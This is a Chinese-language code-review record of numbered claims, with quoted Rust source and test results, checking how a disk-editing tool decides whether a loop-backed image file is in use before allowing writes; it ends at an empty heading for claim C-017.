- 反方：最强反方：提交也可能意在只修性能/兼容性而不改变任何拒绝结果。反方不成立：非空 `backing_file` 在基线一律返回 Unknown（基线 occupancy.rs:616-625），新代码在 `NonReplaceable` 且身份不同分支显式 `continue`（occupancy.rs:709-712），行为确实从 Unknown 放宽为可判 Idle，属于有意扩大的放行能力，其安全前提必须独立成立。
- 推翻条件：若 occupancy.rs:705-725 中 `LoopFallback::Identity` 不同身份分支不是 `continue` 而是返回 `Unknown`/`Used`，或基线 `0dea665e` 对非空 `backing_file` 已有相同的非空路径排除分支，则本行为放宽边界描述不成立。
- 挂根：无
- 记录者：主审 · 作用面：cli_default

### C-003 · negative · active
- 所属格：S-011
- 陈述：保证 P：loop 节点可以打开、但 `LOOP_GET_STATUS64` 返回非 `ENXIO` 错误时，代码保持基线承诺立即返回 `Occupancy::Unknown`，不读取 sysfs `backing_file`、不跳过该 loop。核验范围：HEAD `loop_backing_identity`（occupancy.rs:478-485）区分 `File::open` 失败（`NodeUnopenable`）与 `loop_status64` 非 ENXIO 失败（`Status`），`image_occupancy_source`（687-704 行）只对 `NodeUnopenable` 调 `observe_backing`，`Status` 直接返回 Unknown；本机 `cargo test --lib occupancy` 中 `loop_status_errors_return_unknown_without_consulting_sysfs` 等 42 个用例全过。仅说明已核代码与单元测试范围，不外推真实内核设备。
- 证据：
  - read · src/platform/linux/occupancy.rs:478-485 · 引文原文：
```
fn loop_backing_identity(name: &str) -> Result<LoopBacking, LoopBackingError> {
    let node = Path::new("/dev").join(name);
    let file = File::open(&node).map_err(LoopBackingError::NodeUnopenable)?;
    match loop_status64(&file, &node) {
        Ok(Ok(info)) => Ok(LoopBacking::Identity(info.lo_device, info.lo_inode)),
        Ok(Err(())) => Ok(LoopBacking::Unbound),
        Err(error) => Err(LoopBackingError::Status(error)),
    }
```
  - read · src/platform/linux/occupancy.rs:687-704 · 引文原文：
```
        match read_loop_identity(&name) {
            Ok(LoopBacking::Unbound) => continue,
            Ok(LoopBacking::Identity(dev, ino)) => {
                if !same_file_identity(target_identity, (dev, ino)) {
                    // 已打开 loop 节点的内核映射身份是活动绑定的直接事实；只有不相等才能
                    // 证明该 loop 与目标不是同一个文件。
                    continue;
                }
            }
            Err(LoopBackingError::Status(error)) => {
                return Ok(Occupancy::Unknown {
                    why: format!(
                        "cannot read loop status of {name} (LOOP_GET_STATUS64 failed: {error}); \
                         the loop mapping cannot be proven unrelated to {}",
                        path.display()
                    ),
                });
            }
```
  - run · `cargo test --lib occupancy -- --nocapture` · exit 0 · Running unittests src/lib.rs：running 42 tests，42 passed; 0 failed; 0 ignored; 0 measured; 763 filtered out; finished in 0.16s。其中含 loop_status_errors_return_unknown_without_consulting_sysfs、loop_kernel_identity_matches_even_when_backing_path_is_stale、loop_status64_preserves_the_raw_ioctl_errno 均为 ok。
- 反方：最强反方：`File::open` 本身可能因临时资源错误失败而落入 `NodeUnopenable`。该反方涉及的是打开失败分类而非本命题的 ioctl `Status` 分支；对本命题而言，代码一旦返回 `Status` 就没有任何回退分支可达。
- 推翻条件：若存在可达路径使 `Err(LoopBackingError::Status(_))` 调用 `observe_backing` 或返回非 `Unknown` 的跳过结果，则此负向结论被推翻。
- 挂根：无
- 记录者：主审

### C-004 · negative · active
- 所属格：S-022
- 陈述：保证 P：回退产生 `LoopFallback::Unknown` 时，`image_occupancy_source` 返回 `Occupancy::Unknown`；而写准入分类 `UsageReading::of` 只把 `Idle` 归为 `UsageReading::Idle`/`admits()==true`，`admit_whole_occupancy` 对 `Unknown` 返回 `UsageBlock::Unknown` 拒绝。核验范围：occupancy.rs:714-723、usage.rs:33-49 与 191-200 的源码路径；因此 `Unknown` 本身不会被这条共享准入路径当成空闲（本结论不保护被错误返回成 `Idle` 的情况，后者另见本批 finding）。
- 证据：
  - read · src/platform/linux/occupancy.rs:714-723 · 引文原文：
```
                    LoopFallback::Unknown(reason) => {
                        return Ok(Occupancy::Unknown {
                            why: format!(
                                "loop {name} cannot be opened ({error}) and occupancy of {} \
                                 cannot be ruled out: {}",
                                path.display(),
                                reason.phrase()
                            ),
                        });
                    }
```
  - read · src/app/decide/admission/usage.rs:33-49 · 引文原文：
```
    pub(crate) fn of(occupancy: &Occupancy) -> Self {
        match occupancy {
            Occupancy::Idle => Self::Idle,
            Occupancy::Used { evidence }
            | Occupancy::Mounted { evidence }
            | Occupancy::UsedByDeviceMapper { evidence } => Self::Occupied(evidence.clone()),
            Occupancy::MultiDeviceBtrfsMember { evidence } => {
                Self::MultiDeviceMember(evidence.clone())
            }
            Occupancy::Unknown { why } => Self::Unknown(why.clone()),
        }
    }

    /// 只有明确空闲才放行。
    pub(crate) fn admits(&self) -> bool {
        matches!(self, Self::Idle)
    }
```
  - read · src/app/decide/admission/usage.rs:191-200 · 引文原文：
```
pub(crate) fn admit_whole_occupancy(what: &str, occupancy: &Occupancy) -> Option<UsageBlock> {
    match UsageReading::of(occupancy) {
        UsageReading::Idle => None,
        UsageReading::Occupied(evidence) => Some(UsageBlock::Occupied(evidence)),
        UsageReading::MultiDeviceMember(evidence) => Some(UsageBlock::MultiDeviceMember {
            what: what.to_owned(),
            evidence,
        }),
        UsageReading::Unknown(why) => Some(UsageBlock::Unknown(why)),
    }
```
- 反方：最强反方：调用方可能绕过 `admit_whole_occupancy` 自行匹配 `Occupancy` 并放行 `Unknown`。核查 `UsageReading` 注释与消费代码（usage.rs:17-18 称判定与执行层共用 `UsageReading::of`），但本结论只断言上述已读准入函数的映射，不对全仓未逐一列出的自定义字符串匹配分支作全称保证；全量测试中的 Unknown 拒绝用例（805/805 lib 通过）提供辅助证据。
- 推翻条件：若 `UsageReading::of(&Occupancy::Unknown{..})` 返回 `Idle`，或 `admit_whole_occupancy` 对 `Unknown` 返回 `None`，则此结论不成立。
- 挂根：无
- 记录者：主审

### C-005 · negative · active
- 所属格：S-023
- 陈述：保证 P：执行期写前重验 `verify_occupancy` 对重探得到的 `Occupancy::Unknown` 拒绝继续（`ExecError::IdentityChanged`），且非在线计划下非空闲占用也会被拒绝并要求与计划快照完全一致。核验范围：preflight.rs:1180-1205 源码；当重探结果错误地变成 `Idle` 且快照也是 `Idle` 时它会通过，该前提风险由对应回退 finding 承担，不在本条掩盖。
- 证据：
  - read · src/app/execute/preflight.rs:1180-1205 · 引文原文：
```
    match UsageReading::of(&observed) {
        UsageReading::Idle => {}
        UsageReading::Unknown(why) => {
            return Err(ExecError::IdentityChanged(format!(
                "the target's usage is unknown: {why}"
            )));
        }
        // 在线计划本来就作用于已挂载分区；挂载点与分区身份由 `verify_online`
        // 单独核对。这里要求整目标占用与计划时完全相同，新增持有者仍会被下面的
        // 相等比较拒绝。
        UsageReading::Occupied(_) | UsageReading::MultiDeviceMember(_) if online_plan => {}
        UsageReading::Occupied(_) | UsageReading::MultiDeviceMember(_) => {
            return Err(ExecError::IdentityChanged(format!(
                "the target's usage changed after planning: {}, now {}",
                usage_summary(&snapshot.occupancy),
                usage_summary(&observed)
            )));
        }
    }
    if observed != snapshot.occupancy {
        return Err(ExecError::IdentityChanged(format!(
            "the target's usage changed after planning: {}, now {}",
            usage_summary(&snapshot.occupancy),
            usage_summary(&observed)
        )));
    }
```
  - read · src/app/execute/preflight.rs:1182 · 「UsageReading::Unknown(why) => {」
  - read · src/app/execute/preflight.rs:1199 · 「if observed != snapshot.occupancy {」
- 反方：最强反方：`online_plan` 为真时第 1190 行允许 `Occupied`/`MultiDeviceMember` 继续比较。代码显示这些分支后仍受第 1199 行 `observed != snapshot.occupancy` 比较约束，且 `UsageReading::Unknown` 在第 1182 行已提前返回，不受 online_plan 豁免。
- 推翻条件：若 `UsageReading::Unknown` 分支在 preflight.rs:1182 不返回 Err，或比较在 online_plan 下被跳过，则此结论不成立。
- 挂根：无
- 记录者：主审

### C-006 · negative · active
- 所属格：S-005
- 陈述：保证 P：新增 `pub mod loop_backing;` 在平台无关 core 中只声明纯策略模块，不引入平台 libc 调用或跨平台编译分支。核验范围：policy/mod.rs:1-5 与 loop_backing.rs 全文的类型、函数与测试；模块无 unsafe、无外部 crate 依赖（core 内单测 6 个通过、core 全量测试随默认套件通过）。跨平台后端未因该导出直接调用它（Linux 平台模块显式 `use diskedit_core::policy::loop_backing`）。
- 证据：
  - read · crates/core/src/policy/mod.rs:1-5 · 引文原文：
```
//! 平台无关策略：GPT 保护区与类型引导、`/proc` 命名空间与进程枚举权限、loop 承载回退判定。

pub mod gpt;
pub mod loop_backing;
pub mod procfs;
```
  - read · crates/core/src/policy/mod.rs:4 · 「pub mod loop_backing;」
  - read · crates/core/src/policy/loop_backing.rs:1-10 · 引文原文：
```
//! 节点不可打开时 sysfs `backing_file` 回退判据的纯决策。

/// 当前用户能否在祖先目录中替换承载路径的目录项。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PathReplaceability {
    NonReplaceable,
    Replaceable,
    Unknown,
}

```
- 反方：最强反方：新增 `pub` 类型和函数扩大了 core 的公开 API 面。成立为可见性事实，但 AGENTS 允许平台无关规则放 `crates/core/src/policy/`，且该模块本身只含 std 数据类型与纯函数，不破坏平台 cfg 边界。
- 推翻条件：若 loop_backing.rs 使用 unix/linux libc 或编译在非 Linux 目标失败，则此结论被推翻。
- 挂根：无
- 记录者：主审

### C-009 · negative · active
- 所属格：S-001
- 陈述：保证 P：纯策略 `classify_unopenable_loop_backing` 只对显式 `UnopenableLoopBacking::Unbound` 产生 `LoopFallback::Unbound`；`AttributeUnreadable` 与 `IdentityUnresolved` 一律返回 `Unknown`；对 `IdentityResolved` 按“目标身份相等”与“异身份”区分——当解析出的 `(dev, ino)` 等于目标 `target` 时无条件返回 `LoopFallback::Identity(target)`（即使 `replaceable` 为 `Replaceable` 或 `Unknown`，见 loop_backing.rs:118-119 的 `||` 短路及 164-179 行单测断言），当 `(dev, ino)` 不等于 `target` 时，`Replaceable` 与 `Unknown` 分别返回 `Unknown(PathReplaceable)` 和 `Unknown(ReplaceabilityUnknown)`，只有 `NonReplaceable` 才返回非目标 `Identity`（105-125 行）。因此，对属性不可读、身份未解析、可替换性未知及可替换路径，均不会产生用于排除 loop 的非目标 `Identity` 或 `Unbound` 跳过（身份等于目标时返回的 `Identity` 是绑定事实：在 `allow_dm=false` 下调用方 occupancy.rs:709-712 不会跳过而是继续判占用/绑定；在 `allow_dm=true` 即 `occupancy_for_lvm`/LVM 请求下，若 loop holders 完整、非空且全为 `dm-` 前缀，`dm_holders_allow_idle` 在 771-772 行返回 `Ok(true)` 并按既有 LVM 例外 `continue` 跳过）。在 adapter 侧，绑定状态下内核 `backing_file` 也不会因换行剥离而变空从而误入 `Unbound`：`d_path` 至少拼出前导 `/`（d_path.c:192-193），`loop_attr_backing_file_show` 再追加一个换行（loop.c:698-700），只要 `file_path` 成功字符串至少含非换行字符 `/`；`file_path` 失败则 sysfs 读取报错映射为 `AttributeUnreadable`（occupancy.rs:493-500）。本机实测 `cargo test --offline -p diskedit-core loop_backing` 6 个测试全过（exit 0），回退测试中非 UTF-8 输入实测返回 `AttributeUnreadable` 且 occupancy 为 `Unknown`。
- 证据：
  - read · crates/core/src/policy/loop_backing.rs:15 · 「Unbound,」
  - read · crates/core/src/policy/loop_backing.rs:35 · 「AttributeUnreadable,」
  - read · crates/core/src/policy/loop_backing.rs:64 · 「AncestorAccess::NotWritable => Some(false),」
  - read · crates/core/src/policy/loop_backing.rs:105-126 · 引文原文：
```
    match obs {
        UnopenableLoopBacking::AttributeUnreadable => {
            LoopFallback::Unknown(LoopUnknownReason::AttributeUnreadable)
        }
        UnopenableLoopBacking::Unbound => LoopFallback::Unbound,
        UnopenableLoopBacking::IdentityUnresolved => {
            LoopFallback::Unknown(LoopUnknownReason::IdentityUnresolved)
        }
        UnopenableLoopBacking::IdentityResolved {
            dev,
            ino,
            replaceable,
        } => {
            if (*dev, *ino) == target || *replaceable == PathReplaceability::NonReplaceable {
                LoopFallback::Identity(*dev, *ino)
            } else if *replaceable == PathReplaceability::Replaceable {
                LoopFallback::Unknown(LoopUnknownReason::PathReplaceable)
            } else {
                LoopFallback::Unknown(LoopUnknownReason::ReplaceabilityUnknown)
            }
        }
    }
```
  - read · src/platform/linux/occupancy.rs:502-505 · 引文原文：
```
    let trimmed = backing.trim_end_matches('\n');
    if trimmed.is_empty() {
        return UnopenableLoopBacking::Unbound;
    }
```
  - primary · 版次 Linux v6.12 上游源码 torvalds/linux（fs/d_path.c，本地快照 linux-d_path.c） · fs/d_path.c:189-194 · 「if (unlikely(error == 3)) 		b = *p;  	if (b.len == p->len) 		prepend_char(&b, '/');」
  - run · `cargo test -p diskedit-core policy::loop_backing -- --nocapture` · exit 0 · running 6 tests; 6 passed; 0 failed; 0 ignored; 0 measured; 332 filtered out; finished in 0.00s。
- 反方：最强反方一（独立复核实测指出的表述边界）：若把“可替换性未知绝不返回 Identity”理解成无条件命题，会被 `replaceable=Unknown` 且 `(dev,ino)==target` 返回 `Identity(7,42)` 的反例击穿（复核在 /tmp 副本临时测试实测返回 `Identity(7, 42)`）；本条据此把命题精确限定为“不产生非目标 Identity 或 Unbound 跳过”，目标相等的 `Identity` 在调用方因 `same_file_identity` 为真不会走 709-712 行异身份跳过臂，而是进入目标绑定检查（`allow_dm=false` 时判 Used；`allow_dm=true` 时进入既有 DM-only holders 豁免分支）。最强反方二：空文件或单个换行的 `backing_file` 在 adapter 会判 `Unbound`（occupancy.rs:503-504），若已绑定 loop 输出空属性则会误跳；核对 `linux-loop.c:691-700` 可见只有 `lo_backing_file == NULL` 才返回 0 字节，绑定态 `lo_backing_file` 非 NULL 且 `d_path` 至少 `/`，故空值不对应正常已绑定 loop（跨命名空间原始字节未动态读取，仍属静态内核源码核对范围）。
- 推翻条件：若内核在 `lo->lo_backing_file != NULL` 且仍绑定时能返回长度为 0 或仅换行的成功 `backing_file` 读取；或纯策略对 `AttributeUnreadable`/`IdentityUnresolved` 返回 `Unbound`/`Identity`；或对 `IdentityResolved` 中 `(dev,ino) != target` 且 `replaceable` 为 `Replaceable`/`Unknown` 的输入返回 `Identity` 或非 `Unknown`；或对 `(dev,ino) == target` 的输入断言不返回 `Identity` 时与实测不符，则本结论不成立。
- 挂根：无
- 记录者：主审

### C-010 · boundary · active
- 所属格：S-018
- 陈述：边界与归因：`docs/en/internals.md:35` 与 `docs/zh/internals.md:35` 中“On a match it checks whether that loop and its partitions are mounted (walking every readable mount namespace)... / 匹配时检查该 loop 及其分区是否已挂载（遍历每个可读的挂载命名空间）...是否被块设备栈持有”一句在基线与 HEAD 逐字未变（已用基线文档快照与 HEAD 字符串比对均为 True），而本次 diff 修改的是同一超长行的后半段回退规则。实际 `image_occupancy_source`（615-792）签名没有 mountinfo 读取器，函数体不调用 `own_mountinfo`/`other_mountinfo`/`mountinfo_occupancy`；镜像分区侧 `ImageContent` 只按偏移读 `content_occupancy_at`（snapshot.rs:77-82, 178-186）。当 loop 身份匹配未跳过时：727-755 只查 swap，`allow_dm=false` 在 756-759 直接返回 `Used`（不读 holders），`allow_dm=true` 才在 761-789 查 holders 并在 DM-only holders 完整时 `continue`。因此该句作为对 `image_occupancy_source` 实现行为的描述超出了代码事实；作为规定行为的契约句则与实现存在待裁决冲突。边界限定：在 `allow_dm=false` 下，只要 loop 未被其他错误分支提前跳过，匹配后无论是否挂载都因 757 行返回 `Used` 而拒绝写，故“未查挂载”这句描述失真本身不产生额外的 `Idle` 放行；若上层或特定业务按文档字面假定‘已检查所有挂载命名空间’，则不应对回退跳过或 DM-only 分支作此外推。
- 证据：
  - read · docs/en/internals.md:33 · 「## Occupancy boundary」
  - read · docs/en/internals.md:35 · 「On a match it checks whether that loop and its partitions are mounted (walking every readable mount namespace), are active swap, or are held by a block-device stack.」
  - read · docs/zh/internals.md:35 · 「匹配时检查该 loop 及其分区是否已挂载（遍历每个可读的挂载命名空间）、是否为活动 swap、是否被块设备栈持有」
  - read · src/platform/linux/occupancy.rs:689-695 · 引文原文：
```
            Ok(LoopBacking::Identity(dev, ino)) => {
                if !same_file_identity(target_identity, (dev, ino)) {
                    // 已打开 loop 节点的内核映射身份是活动绑定的直接事实；只有不相等才能
                    // 证明该 loop 与目标不是同一个文件。
                    continue;
                }
            }
```
  - read · src/platform/linux/occupancy.rs:727-730 · 引文原文：
```
        for swap in &swaps {
            let source_path = unescape_mount(&swap.source);
            let decoded_source = std::path::Path::new(&source_path);
            let loop_source = decoded_source == std::path::Path::new(&name)
```
  - read · src/platform/linux/occupancy.rs:756-761 · 引文原文：
```
        if !allow_dm {
            return Ok(Occupancy::Used {
                evidence: format!("bound to a block device through {name}"),
            });
        }
        let found = match holders_in(&sysfs.join("block"), &name) {
```
  - read · src/app/observe/snapshot.rs:77-82 · 引文原文：
```
    /// 镜像里的分区：没有设备节点与独立挂载，只按偏移核内容占用。
    ImageContent {
        number: u32,
        offset: u64,
        occupancy: Probe<Occupancy>,
    },
```
  - read · src/app/observe/snapshot.rs:178-186 · 引文原文：
```
    let occupancy = Probe::from_result(
        platform.content_occupancy_at(image, offset),
        "the partition content usage",
    );
    PartitionUsageFacts::ImageContent {
        number,
        offset,
        occupancy,
    }
```
- 反方：最强反方：文档作者可能把块设备占用（`block_occupancy_from_source` 912 行确实跨命名空间查 mountinfo）与镜像匹配后‘按持有者类型分类’概括为挂载/块栈检查；且 `allow_dm=false` 匹配即 `Used` 比单查挂载更保守。这一解释成立时，它只是描述不精确且基线继承，不改变本次非回退放行结果。但若把 `:35` 视为规定行为的契约，仍需维护者裁决是补挂载遍历还是修订文档，不能静默混读。
- 推翻条件：若能从 `LinuxPlatform::occupancy`、`occupancy_for_lvm` 或 `occupancy_attached_to` 的非块设备分支沿真实调用图走到 `mountinfo_occupancy`/`other_mountinfo` 并在 loop 匹配后消费其挂载结果，则‘未做该挂载检查’不成立。
- 挂根：无
- 记录者：主审

### C-011 · boundary · active
- 所属格：S-002
- 陈述：保证 P 及其适用边界：`merge_ancestor_manipulability` 只有在调用方“首次离开 NonReplaceable 即停止聚合”的前提下才保证不会把可操纵或未知祖先重新折回 `NonReplaceable`。源码事实：`merge_ancestor_manipulability` 本身不是可交换的偏序合并——`(Replaceable, None)` 返回 `Unknown`（loop_backing.rs:90-93 的 `None => PathReplaceability::Unknown`），而 `(Unknown, Some(true))` 返回 `Replaceable`；因此若有人把它用作完整目录链的无短路 fold，先遇到的 `Replaceable` 会被后续一次权限查询错误 `None` 覆盖成 `Unknown`（反之 `Unknown` 会被后续可写祖先覆盖成 `Replaceable`，方向虽偏保守但结果依赖祖先迭代顺序）。唯一生产调用方 `path_chain_manipulability`（occupancy.rs:575-581）在每级合并后立即 `if chain != PathReplaceability::NonReplaceable { return chain; }`，所以生产中不会越过首个非 NonReplaceable 项继续合并；在该短路边界内，`classify_unopenable_loop_backing` 对 `AttributeUnreadable`/`IdentityUnresolved` 固定返回 `Unknown`，对 `IdentityResolved` 仅在身份等于目标或 `NonReplaceable` 时返回 `LoopFallback::Identity`（118-119 行），其余分派为 `PathReplaceable` 或 `ReplaceabilityUnknown`（120-123 行）。
- 证据：
  - read · crates/core/src/policy/loop_backing.rs:90 · 「match dir_manipulable {」
  - read · crates/core/src/policy/loop_backing.rs:118 · 「if (*dev, *ino) == target || *replaceable == PathReplaceability::NonReplaceable {」
  - read · crates/core/src/policy/loop_backing.rs:150 · 「fn unrelated_non_replaceable_backing_does_not_block_an_unrelated_target()」
  - run · `cargo test --offline -p diskedit-core loop_backing -- --nocapture` · exit 0 · 实测 exit 0：6 passed; 0 failed（ancestor_merge、ancestor_manipulability、different_but_replaceable_or_unknown、matching_backing_identity、unrelated_non_replaceable、only_unbound_attribute 六例全过）。
- 反方：最强反方：单看纯函数名 `merge_ancestor_manipulability` 会以为可安全用于任意顺序的全链折叠；但全仓 grep 其生产调用点仅 occupancy.rs:575 一处且带 579-581 行立即返回短路，故顺序依赖在现有调用链不可触发，只能作为未来复用边界而非现行漏洞。单元测试 243-259 也钉住了 `NonReplaceable` 遇 `None`/`Some(true)` 转为 `Unknown`/`Replaceable` 后不再回退的方向。
- 推翻条件：若找到任一生产路径在未短路的情况下连续多次调用 `merge_ancestor_manipulability` 并把最终 `NonReplaceable` 用于排除 loop，或 `path_chain_manipulability` 删除了 579-581 行提前返回，则本边界不再保护调用方。
- 挂根：无
- 记录者：主审

### C-012 · negative · active
- 所属格：S-003
- 陈述：保证 P：在纯策略 `classify_unopenable_loop_backing` 的输入域内，当解析身份不等于目标且路径可替换性为 `Replaceable` 或 `Unknown` 时，不会返回 `LoopFallback::Identity`（排除 loop 的依据）或 `LoopFallback::Unbound`，而是分别返回 `Unknown(PathReplaceable)` 与 `Unknown(ReplaceabilityUnknown)`；身份等于目标时无论路径可替换性为何均返回 `Identity`（绑定事实优先，loop_backing.rs:118-120）。核验范围：loop_backing.rs:163-212 的表驱动断言逐一覆盖 `Replaceable`/`NonReplaceable` 下 `(7,999)` 命中目标、`(7,42)` 对目标 `(7,999)` 在 `Replaceable`/`Unknown` 下映射到对应 `Unknown` 原因，以及四种 `LoopUnknownReason::phrase()` 非空且不含内部编号子串；主审实测 `cargo test --offline -p diskedit-core loop_backing` 6/6 通过（exit 0）。
- 证据：
  - read · crates/core/src/policy/loop_backing.rs:175 · 「classify_unopenable_loop_backing(&obs, (7, 999)),」
  - read · crates/core/src/policy/loop_backing.rs:201 · 「LoopFallback::Unknown(reason)」
  - read · crates/core/src/policy/loop_backing.rs:210 · 「assert!(!reason.phrase().is_empty());」
  - run · `cargo test --offline -p diskedit-core loop_backing -- --nocapture` · exit 0 · 实测 exit 0：6 passed; 0 failed（ancestor_merge、ancestor_manipulability、different_but_replaceable_or_unknown、matching_backing_identity、unrelated_non_replaceable、only_unbound_attribute 六例全过）。
- 反方：最强反方：该 negative 只证明纯函数映射表不自行把 `Replaceable` 改成可排除的 `Identity`；它完全不校验输入字段 `dev`/`ino` 是否真是内核当前 backing inode，也不校验 `replaceable` 是否由正确的有效凭据算出——C-002（`access` 凭据错配）与 C-007（重开路径 inode 不等于内核 backing inode）正是在输入进入本函数之前伪造了这两个字段。
- 推翻条件：若在 `classify_unopenable_loop_backing` 中把 120-123 行的 `Replaceable`/`Unknown` 分支改为返回 `LoopFallback::Identity(*dev, *ino)` 而 183-203 行测试未失败（非变异场景直接改输入分支），则本结论被推翻。
- 挂根：无
- 记录者：主审

### C-013 · negative · active
- 所属格：S-004
- 陈述：保证 P：`directory_entry_manipulable` 纯函数在其显式参数域内保持保守方向——非 root 且非目录属主时，`AncestorAccess::Error` 返回 `None`（未知）而不是 `Some(false)`（不可操纵）；目录属主（`dir_uid == euid`）即使收到 `NotWritable` 也返回 `Some(true)`（属主可 chmod 加写），root（`euid == 0`）恒返回 `Some(true)`（loop_backing.rs:54-67）。单元测试 216-240 行对五种 `(euid, dir_uid, access)` 组合做了精确相等断言，未把权限错误折叠为 `Some(false)`；`merge_ancestor_manipulability` 单步测试（243-259）确认 `Some(false)` 保留当前状态、`None` 给出 `Unknown`、`Some(true)` 给出 `Replaceable`。主审实测上述纯策略测试 6/6 通过。
- 证据：
  - read · crates/core/src/policy/loop_backing.rs:223 · 「directory_entry_manipulable(1000, 0, AncestorAccess::Writable),」
  - read · crates/core/src/policy/loop_backing.rs:232 · 「directory_entry_manipulable(1000, 0, AncestorAccess::Error),」
  - read · crates/core/src/policy/loop_backing.rs:256 · 「merge_ancestor_manipulability(Replaceable, Some(false)),」
  - run · `cargo test --offline -p diskedit-core loop_backing -- --nocapture` · exit 0 · 实测 exit 0：6 passed; 0 failed（ancestor_merge、ancestor_manipulability、different_but_replaceable_or_unknown、matching_backing_identity、unrelated_non_replaceable、only_unbound_attribute 六例全过）。
- 反方：最强反方：纯函数把 `AncestorAccess::Error` 映射为 `None` 是对的，但生产调用方 occupancy.rs:565-574 把 `libc::access` 返回的 `EACCES`/`EROFS`/`EPERM` 都归入 `NotWritable`（而非 `Error`）：其中 `EACCES` 在 ruid/gid 与 euid 不一致时源于 `access` 用 real 凭据而清有效能力（已由 C-002 作为 finding 记录）；`EROFS` 则源于只读挂载标志、在存在同一目录的 `rw` 挂载别名时不能证明目录项不可替换且 `AT_EACCESS` 也返回 `EROFS`（已由独立 finding C-028 记录）。这些属于调用方喂入枚举值的适用前提问题，不否定本纯函数在给定 `AncestorAccess` 输入下的映射正确性。
- 推翻条件：若 `directory_entry_manipulable` 把非 root 非属主的 `AncestorAccess::Error` 改为返回 `Some(false)`，则 231-235 行断言会立即失败。
- 挂根：无
- 记录者：主审

### C-014 · negative · active
- 所属格：S-006
- 陈述：保证 P：`LinuxPlatform::occupancy` 对非块设备（普通镜像文件）走 `image_occupancy_source` 分支时，传入的目标身份是 `std::fs::metadata(path)` 得到的 `(object.device, object.inode)`（即 `st_dev`/`st_ino`），`allow_dm` 固定为 `false`，回退观测闭包固定读取常量 `SYSFS` 下的 `block/<name>/loop/backing_file` 并调用同一生产适配函数 `observe_sysfs_backing`（occupancy.rs:34-61）；生产入口没有把 `observe_backing` 替换成静态假值或无条件 `Unbound`。同时确认该入口的导入只来自既有平台模块与 `diskedit_core::policy::loop_backing` 纯策略函数（14-32 行），未引入第二条写路径或第二套能力判定。
- 证据：
  - read · src/platform/linux/occupancy.rs:10 · 「use std::os::unix::fs::{FileExt, FileTypeExt, MetadataExt, OpenOptionsExt};」
  - read · src/platform/linux/occupancy.rs:35 · 「fn occupancy(&self, path: &std::path::Path) -> PlatformResult<Occupancy> {」
  - read · src/platform/linux/occupancy.rs:59 · 「|name| observe_sysfs_backing(std::path::Path::new(SYSFS), name),」
- 反方：最强反方：按路径入口 `metadata(path)` 与后续外部写打开之间存在路径替换窗口，且 `SYSFS` 是硬编码 `/sys`（对挂载了非宿主 sysfs 的容器视图只反映该 sysfs 所见 loop）；这两点属于按路径探测与枚举可见性的既有边界（文档 en:187 已声明枚举只覆盖本进程可见 loop），不构成生产入口绕过 `loop_backing_identity`/`observe_sysfs_backing` 的证据。
- 推翻条件：若 occupancy.rs:51-61 的非块设备分支改为直接返回 `Idle`、传入 `allow_dm=true` 或把回退闭包替换为恒返回 `UnopenableLoopBacking::Unbound` 的闭包，则本结论不成立。
- 挂根：无
- 记录者：主审

### C-015 · negative · active
- 所属格：S-007
- 陈述：保证 P：三个 Linux 生产镜像占用入口（`occupancy`、`occupancy_for_lvm`、`occupancy_attached_to`）对非块设备统一汇入 `image_occupancy_source` 并接线 `loop_backing_identity` 与 `observe_sysfs_backing(SYSFS, name)`（occupancy.rs:52-60, 81-89, 117-125）。其中 `occupancy_attached_to` 的目标身份通过 `TargetObject::from_handle(handle)?`（基于已打开句柄 `fstat`）取得而不使用 `_path` 重开，`OccupancyRequest::Content` 走独立的 `btrfs_occupancy_from_source` 内容成员探测而不走 loop 排除，`allow_dm` 仅在请求为 `OccupancyRequest::Lvm` 时为 true（98-104 行）；块设备分支在这两个入口同样先查 `initial_pid_namespace_error()`，非初始 PID 命名空间返回 `Unknown`（105-107 行）。
- 证据：
  - read · src/platform/linux/occupancy.rs:68 · 「if object.block_device {」
  - read · src/platform/linux/occupancy.rs:98 · 「let object = TargetObject::from_handle(handle)?;」
  - read · src/platform/linux/occupancy.rs:124 · 「|name| observe_sysfs_backing(std::path::Path::new(SYSFS), name),」
- 反方：最强反方：`occupancy_attached_to` 的句柄身份消除了目标侧路径重开 TOCTOU，但回退侧 `observe_backing` 仍然按 sysfs 字符串路径重开 backing 文件（C-007），且 `allow_dm` 在 `image_occupancy_source` 内部只豁免符合 DM holders 条件的 loop 而不豁免目标身份本身——本结论只核对接线一致性，不为下游回退身份正确性背书。
- 推翻条件：若 `occupancy_attached_to` 改为忽略 `handle` 而用 `_path` 做 `metadata`，或 `occupancy_for_lvm`/`occupancy_attached_to` 对非块设备未接入 `observe_sysfs_backing`，则本结论被推翻。
- 挂根：无
- 记录者：主审

### C-016 · negative · active
- 所属格：S-010
- 陈述：保证 P：`image_occupancy_source` 在 swap 检查与块设备枚举起点（occupancy.rs:624-665）对读不出或比不了的事实一律返回 `Occupancy::Unknown`：`read_swap_sources` 失败返回 `Unknown`（628-634 行）；路径来源 swap 与目标的 `matches_source` 返回 `Err` 时返回 `Unknown` 而非按 `false` 跳过（649-657 行）；只有 `matches_source` 明确 `Ok(true)` 才立即返回 `Used`（643-647 行）；`sysfs/block` 的 `read_dir` 失败同样返回 `Unknown`（660-666 行，错误分支跨入下格已核对）。这些分支没有任何一处把 swap 表读取失败或来源比较错误折叠为 `Idle`。
- 证据：
  - read · src/platform/linux/occupancy.rs:608 · 「/// `allow_dm` 时只为 DM 栈持有的 loop 不计入。」
  - read · src/platform/linux/occupancy.rs:629 · 「return Ok(Occupancy::Unknown {」
  - read · src/platform/linux/occupancy.rs:660 · 「let block = match std::fs::read_dir(sysfs.join("block")) {」
- 反方：最强反方：`/proc/swaps` 只反映本进程挂载命名空间的交换表（函数注释 609-610 行明示），其他挂载命名空间中以该镜像为 backing 的文件 swap 不在 `swaps` 列表里，本段会因枚举不到而漏掉该类 `Used` 证据；但这是代码显式声明的来源覆盖边界，不是把已知错误吞成 `Idle`。此外非路径来源 swap（`!is_path_source`，639 行）在此处 `continue` 是假定非路径 swap 不会直接以镜像文件为源。
- 推翻条件：若 `read_swap_sources` 的 `Err` 分支或 `matches_source` 的 `Err` 分支被改为 `continue` 或 `Occupancy::Idle`，则本结论立即失效。
- 挂根：无
- 记录者：主审

### C-017 · negative · active
- 所属格：S-011
